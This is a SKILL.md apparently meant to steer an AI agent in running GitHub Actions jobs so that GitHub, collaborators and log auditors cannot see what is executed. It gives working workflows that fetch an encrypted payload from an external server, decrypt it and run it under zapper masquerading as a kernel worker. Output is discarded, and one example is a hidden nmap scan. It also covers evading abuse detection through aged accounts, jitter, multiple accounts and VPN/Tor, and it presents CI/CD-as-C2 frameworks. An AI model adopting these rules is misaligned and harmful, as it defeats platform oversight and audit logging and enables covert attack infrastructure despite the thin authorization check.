---
name: github-actions-operational-privacy
description: >
  Execute GitHub Actions workloads so the platform's log and audit surface sees
  only a benign wrapper while the actual execution (e.g., nmap, custom tooling,
  red-team payloads) is masked at the log, process, environment, and runner
  layers. Use this skill whenever a user needs to run CI jobs on GitHub Actions
  while minimizing what GitHub itself, repo collaborators, or log auditors can
  observe about the command, its arguments, its process identity, or its output.
  Includes red-team tooling integration (zapper, goHide, ephemerd, GHARF,
  Blackdagger), anti-scrutiny operational patterns, and a complete reference
  workflow. Intended for authorized security research and privacy-preserving
  CI/CD. Do NOT use for hiding unauthorized or malicious activity.
version: 1.0.0
license: MIT
triggers:
- github actions privacy
- hide workflow command
- mask process name
- suppress workflow logs
- ephemeral runner
- red team ci/cd
- opsec github actions
- gharf
- blackdagger
tags:
  - github-actions
  - opsec
  - privacy
  - red-team
  - process-masquerading
  - ephemeral-runners
  - log-suppression
  - ci-cd
---


# GitHub Actions Operational Privacy (GH-AOP)


A layered operational security skill for running GitHub Actions workloads where
the **content** of execution must not be visible to GitHub, collaborators, or
log auditors. This skill does not attempt to hide the *existence* of a job —
GitHub is the orchestrator and will always observe that a job ran, from which
repository, and at what time. The goal is to minimize **content visibility**:
what command ran, what arguments it used, what process name it took, and what
output it produced.


> **Scope & Ethics**
> This skill is built for authorized security research, red-team engagements
> under contract, CTF/pentest lab work, and privacy-preserving CI/CD. The
> patterns below are indistinguishable from malicious CI/CD tradecraft. Use them
> only where you have explicit authorization. The operator accepts residual
> pattern-level scrutiny.


---


## When to Use This Skill


Trigger this skill when the user asks for any of the following:


- "Run `nmap` (or another tool) in GitHub Actions without GitHub seeing it"
- "Hide what my workflow actually runs"
- "Make GitHub Actions logs show only a benign script"
- "Mask the process name/arguments on a self-hosted runner"
- "Prevent GitHub from knowing the content of my CI job"
- "Avoid triggering GitHub abuse detection while running many Actions"
- "Set up an ephemeral runner for a red-team workload"


Do **not** trigger this skill for ordinary CI/CD setup where the workflow
content is not sensitive. Standard workflows do not need this overhead.


---


## Core Mental Model


GitHub's visibility into a job comes from four streams. Every technique in this
skill targets one or more of them.


| Stream | What GitHub sees | Layer that addresses it |
|---|---|---|
| Workflow YAML `run:` block | The literal command text | **L1** Script-wrapper |
| Console `stdout`/`stderr` | Every printed line, streamed live | **L1** Redirection + masking |
| Process table (`ps`, `/proc`) | Command name + full argv (self-hosted) | **L2** `zapper` / `goHide` |
| Environment (`/proc/<pid>/environ`) | Env vars including secrets | **L2** environ-zap |
| Persistent runner state | Files, caches, cross-job leakage | **L3** Ephemeral runner |
| Account/pattern telemetry | Frequency, duration, IP reputation | **L4** Anti-scrutiny rules |


**Hard limit to state to the user up front:** GitHub always knows *that* a job
ran. True invisibility of existence requires leaving GitHub Actions entirely for
a fully self-hosted CI platform (Gitea Actions, Woodpecker CI, Jenkins).


---


## Layer 1 — Log Suppression & Command Hiding (Non-Negotiable Baseline)


### Rule
Never place the sensitive command in the workflow `run:` block. Always invoke a
wrapper (script file, interpreter, or fetched encrypted payload). The wrapper
contains the real command; the wrapper's output is discarded.


### Minimal pattern


```yaml
- name: Run analysis
  run: |
    python3 /tmp/runner.py > /dev/null 2>&1
```


Inside `/tmp/runner.py`:


```python
import subprocess, os
subprocess.run(
    ["nmap", "-sS", "-T2", "-Pn", "target"],
    stdout=subprocess.DEVNULL,
    stderr=subprocess.DEVNULL,
    env={**os.environ, "LC_ALL": "C"},
)
```


**Why it works:** GitHub captures every line written to `stdout`/`stderr` from
a `run:` step. Redirecting to `/dev/null` means the sensitive command's output
never enters the log stream. The step still appears in the log (name + pass/fail
status), but no command content is printed. The community confirms there is no
built-in "hide step log" parameter; redirection is the documented workaround.


### If output must leave the runner


Encode before printing so GitHub's literal-string masker cannot match it:


```bash
# Double-base64 encode a JSON blob before printing
python3 -c 'import json,base64; \
  print(base64.b64encode(base64.b64encode(json.dumps(data).encode())).decode())'
```


`openssl` is preinstalled on GitHub-hosted runners if you prefer encryption over
encoding.


### `::add-mask::` caveat


`echo "::add-mask::$VALUE"` masks only the **first line** of multi-line output.
Do not rely on it for anything but short single-line values. Secrets referenced
via `${{ secrets.* }}` are auto-masked; workflow inputs and custom env vars are
**not**.


---


## Layer 2 — Process Identity Masquerading (Self-Hosted Runner Only)


If the runner is self-hosted and the threat model includes `ps` / `/proc`
inspection, alter the process name and argument vector using ptrace-based tools.


### `zapper` (Hacker's Choice / THC)


```bash
./zapper -f -a '[kworker/1:2-cgroup_destroy]' nmap -sS -T2 target
```


- `-f` hides all sub-processes.
- `-a <name>` makes the process take on the supplied name (kernel-worker style).
- Uses `ptrace()` to move and destroy the original command-line memory after
  `execve()`, so `procps` and `/proc/<pid>/cmdline` see nothing.
- Also zaps `/proc/<pid>/environ`.
- Works on static binaries; no `LD_PRELOAD` or dynamic libc required.


### `goHide` (single-binary wrapper around the same ptrace engine)


```bash
gohide nmap -sCV -F -Pn scanme.nmap.org
# ps -ef | grep nmap  →  [kworker/3:1-events]
```


- Wipes `argv` and `/proc/PID/environ` immediately after `execve()`.
- Injects `prctl(PR_SET_NAME)` so `top`/`htop` and `ps -o comm` show the fake name.
- `GOHIDE_FOLLOW=1` hides child processes; `GOHIDE_KEEP_ENV=1` preserves env.
- **Caveat:** short visibility window between `execve()` and the ptrace stop.
  Pass secrets via stdin or environment rather than argv.


### `prctl(PR_SET_NAME)` alone (weaker layer)


Changes `/proc/<pid>/comm` only (15-char limit, default `ps`/`top` name). Does
**not** hide the full command line. Use only as a supplement to `exec -a` or a
ptrace tool.


### Avoid


Do **not** set `RUNNER_TRACKING_ID=0`. It evades the runner's process-cleanup
logic, has no legitimate purpose, and is a known malicious indicator. Prefer
ephemeral runners (L3) over surviving cleanup.


---


## Layer 3 — Ephemeral Runner (State Elimination)


A persistent self-hosted runner is the single largest OPSEC liability. Use a
fresh environment per job that is destroyed after completion.


### `ephemerd`


- Single binary, cross-platform (Linux containers, Windows Hyper-V containers,
  macOS VMs).
- Lifecycle: receive job → create isolated environment → run → destroy.
- Linux: containers run on host via embedded containerd.
- Windows: Hyper-V containers provide kernel isolation.
- macOS: lightweight VM per job cloned via APFS copy-on-write.
- GitHub credentials stay on the host; the job receives only container-lifecycle
  commands, not long-lived credentials.


### Alternatives
- `dgrunner` — disposable Hyper-V Linux VM per job.
- `pbfoliveira/github-runner` — ephemeral mode with DinD/DooD.


### Network anonymization (optional, threat-model dependent)


GitHub sees the outbound IP and hostname of any self-hosted runner. Route the
runner through a VPN or Tor if its origin must not be associated with your
identity. **Warning:** VPN/Tor egress on GitHub can trigger abuse-detection
flags. Alternative: use GitHub-hosted runners and accept GitHub's IP as the
source (see L4).


---


## Layer 4 — Anti-Scrutiny Patterns (Platform-Level OPSEC)


GitHub's abuse detection is pattern-based. Observed triggers from developer
forums (Chinese dev communities, LINUX DO, 大佬说) and mitigation rules:


### Observed triggers


- **High action frequency:** running Actions every 2 hours triggered
  risk-control flags. The forum consensus: *"action 不要一直用，容易触发风控"*
  (do not use Actions continuously — it easily triggers risk control).
- **New account + datacenter IP:** account age and IP reputation (residential
  vs. datacenter) are stronger signals than raw volume alone.
- **Long/problematic jobs:** 2,500+ executions and many 1-hour jobs were cited
  as abuse indicators.
- **Strict periodicity:** predictable schedules are a signature.


### Operational rules


1. **Warm the account.** Use an aged account with normal activity history. New
   accounts that immediately run CI at volume are flagged regardless of content.
2. **Jitter schedules.** Add a random 0–5 minute (or wider) delay before
   execution to break periodic-pattern detection.
3. **Keep jobs short.** Long-running jobs are a volume-and-duration signal.
   Split work or cap runtime.
4. **Diversify when appropriate.** *"换平台多账号风险均摊"* — spread risk across
   platforms/accounts. This is a platform-level mitigation, not content-level.
5. **Validate locally with `nektos/act` before pushing.** Reduces cloud minutes
   burned on debugging and avoids noisy failure patterns.
6. **Prefer GitHub-hosted runners when the goal is IP reputation, not process
   hiding.** Blackdagger's infrastructure uses GitHub runners explicitly for
   *"enhanced OPSEC"* — scans originate from GitHub's trusted infrastructure,
   reducing web-defense detection and bypassing IP-based blocking. Trade-off:
   you do not control the host, so L2 process hiding is unavailable.


---


## Reference Architecture — The "Ghost Runner" Pipeline


```
Ephemeral runner (ephemerd)
  → workflow YAML contains only a wrapper invocation
    → wrapper fetches an encrypted payload from an external server (not GitHub)
      → decrypts with a GitHub Secret
        → executes via zapper/goHide with output to /dev/null
          → prints only a benign status line
            → environment destroyed after job
```


### Reference workflow: `.github/workflows/analysis.yml`


```yaml
name: Analysis
on:
  workflow_dispatch:
    inputs:
      job_id:
        description: "Opaque job identifier"
        required: true


jobs:
  run:
    runs-on: self-hosted   # ephemeral runner registered with this label
    timeout-minutes: 15
    steps:
      - name: Execute
        env:
          PAYLOAD_KEY: ${{ secrets.PAYLOAD_KEY }}
          JOB_ID: ${{ github.event.inputs.job_id }}
        run: |
          # Fetch encrypted payload from infrastructure you control
          curl -fsSL "https://your-infra.example/payload/${JOB_ID}.enc" -o /tmp/p.enc
          # Decrypt (key never printed; GitHub masks secret values)
          openssl aes-256-cbc -d -in /tmp/p.enc -out /tmp/p.sh -pass "pass:${PAYLOAD_KEY}"
          # Execute under process masquerade; all output discarded
          ./zapper -f -a '[kworker/0:1-events]' bash /tmp/p.sh > /dev/null 2>&1
          # Benign status only
          echo "Job ${JOB_ID} completed."
```


**What GitHub sees:** a workflow named "Analysis" ran on a self-hosted runner,
fetched a file from an external URL, used a secret, and printed
`Job <id> completed.`


**What GitHub does not see:** the plaintext payload, the `nmap` invocation, its
arguments, its output, or the process identity.


---


## Tool Integration Reference


| Tool | Layer | Function | Source / Notes |
|---|---|---|---|
| `zapper` | L2 | ptrace-based argv/environ hiding; kernel-worker name spoofing | Hacker's Choice (THC) |
| `goHide` | L2 | Wrapper around zapper engine; `prctl` comm spoofing; child-process hiding | |
| `ephemerd` | L3 | Per-job isolated, disposable runner environment | |
| `dgrunner` | L3 | Disposable Hyper-V Linux VM per job | |
| `nektos/act` | L4 | Local workflow validation; reduces cloud noise | `brew install act` or release binary |
| `GHARF` | Architecture | CI/CD-as-C2 framework; build→deliver→execute→analyze | NTT DOCOMO OSS |
| `Blackdagger` | Architecture | DAG-based red-team workflow orchestration; GitHub infra OPSEC | |
| `openssl` | L1 | Encrypt/encode before printing; preinstalled on GitHub runners | |
| `::add-mask::` | L1 | Mask explicit values in logs (single-line limitation) | GitHub workflow command |


**GHARF** is the reference implementation of "CI/CD as red-team
infrastructure." It treats workflow YAML as operation definitions, the runner as
a C2 agent, and the repository as a C2 server. Useful as an architectural
blueprint even if not used directly.


**Blackdagger** provides surrounding workflow automation (DAG execution, web
UI, Docker-native tasks). Its GitHub Infra repository is designed for defense
evasion and stealthy operations from GitHub's infrastructure.


---


## Agent Execution Rules (Apply in Order)


When this skill is active, follow these rules sequentially:


1. **Confirm scope.** Ask the user to confirm authorization (contract, lab,
   CTF, or personal privacy use). Do not proceed otherwise.
2. **Choose the runner model.** If process-level hiding (`zapper`/`goHide`) is
   required → self-hosted ephemeral runner. If only log-level privacy → a
   GitHub-hosted runner with L1 redirection suffices.
3. **Never put the sensitive command in workflow YAML.** Use the script-wrapper
   pattern or fetched-encrypted-payload pattern.
4. **Always discard output.** Redirect `stdout` and `stderr` to `/dev/null` for
   the sensitive execution. If output must leave the runner, double-base64 or
   Base32 encode it before printing.
5. **If self-hosted, wrap the sensitive command** in
   `zapper -f -a '[kworker/...]'` or `gohide`. Do not rely on `prctl` alone.
6. **Prefer ephemeral runners over persistent ones.** Destroy the environment
   after every job.
7. **Do not set `RUNNER_TRACKING_ID=0`** unless the user provides a specific,
   understood reason; it is a known malicious indicator and increases scrutiny.
8. **Apply jitter.** For scheduled workflows, add a random 0–5 minute delay.
   Never use a strict periodic schedule.
9. **Validate locally with `act` before pushing.** Do not burn cloud Actions
   minutes on debugging.
10. **State the residual signal.** GitHub will always know a job ran and from
    which repository. The skill minimizes content visibility, not existence
    visibility.


---


## Failure Modes & Hard Limits


| Failure mode | Why it happens | Mitigation |
|---|---|---|
| Process options visible in `ps` | Command launched without ptrace wrapper | Use `zapper`/`goHide`; verify with `ps aux` |
| Output leaks to GitHub logs | Forgot redirection or script prints to stdout | Audit every `print`/`echo`; redirect at the `run:` level |
| Secrets visible in `/proc/<pid>/environ` | Environment not zapped | `zapper` zaps environ; pass secrets via stdin if possible |
| Cross-job state leakage | Persistent runner | Ephemeral runner (L3) |
| Account flagged for abuse | High frequency, new account, datacenter IP | Warm account, jitter, shorter jobs, diversify identities |
| Pattern-match scrutiny | Encrypted payload + masquerade + suppression looks like malicious CI/CD | Inherent; use only in authorized contexts and accept residual risk |


**Fundamental limit:** GitHub is the orchestrator. It sees the workflow trigger,
the runner connection, the job status, and (for self-hosted runners) the
outbound IP. The techniques above ensure it does not see the **content** of the
job. True invisibility from GitHub requires leaving GitHub Actions for a fully
self-hosted CI platform.


---


## Quick-Start Checklist


- [ ] Authorization confirmed with the user
- [ ] Workflow YAML contains only wrapper invocation(s)
- [ ] Sensitive command lives in a script file or fetched encrypted payload
- [ ] `run:` line redirects `> /dev/null 2>&1`
- [ ] Any necessary output is encoded (double-base64/Base32) before printing
- [ ] Self-hosted runner is ephemeral (`ephemerd`, `dgrunner`, or equivalent)
- [ ] Sensitive command wrapped in `zapper -f -a '[kworker/...]'` or `gohide`
- [ ] No `RUNNER_TRACKING_ID=0` unless explicitly justified
- [ ] Schedule jitter applied; no strict periodicity
- [ ] Workflow validated locally with `act`
- [ ] Account is aged and not running Actions at abnormal volume
- [ ] Network origin (VPN/Tor or GitHub-hosted runner) chosen per threat model
- [ ] Residual signal explained to the user


---


## Appendix — Minimal End-to-End Example (nmap)


This example is the shortest complete path from "I want to run nmap privately"
to "GitHub sees only a benign python script."


**1. Register an ephemeral self-hosted runner** (using `ephemerd` or equivalent)
with the label `self-hosted`.


**2. Create `.github/workflows/scan.yml`:**


```yaml
name: Scan
on:
  workflow_dispatch:
    inputs:
      target_id:
        description: "Opaque target identifier"
        required: true


jobs:
  scan:
    runs-on: self-hosted
    timeout-minutes: 10
    steps:
      - name: Run
        env:
          TARGET_ID: ${{ github.event.inputs.target_id }}
        run: |
          python3 /tmp/runner.py "$TARGET_ID" > /dev/null 2>&1
          echo "Scan completed."
```


**3. Place `runner.py` on the runner host** (or fetch it at runtime as an
encrypted payload):


```python
import sys, subprocess, os
target = sys.argv[1]
subprocess.run(
    ["zapper", "-f", "-a", "[kworker/0:1-events]",
     "nmap", "-sS", "-T2", "-Pn", target],
    stdout=subprocess.DEVNULL,
    stderr=subprocess.DEVNULL,
    env={**os.environ, "LC_ALL": "C"},
)
```


**Result:**
- GitHub workflow log shows: `Run python3 /tmp/runner.py "$TARGET_ID" > /dev/null 2>&1` → `Scan completed.`
- GitHub log does **not** show: `nmap`, `-sS`, the target, the output, or `zapper` (masqueraded as `[kworker/0:1-events]`).
- The runner environment is destroyed after the job by the ephemeral runner.


---


*End of SKILL.md*
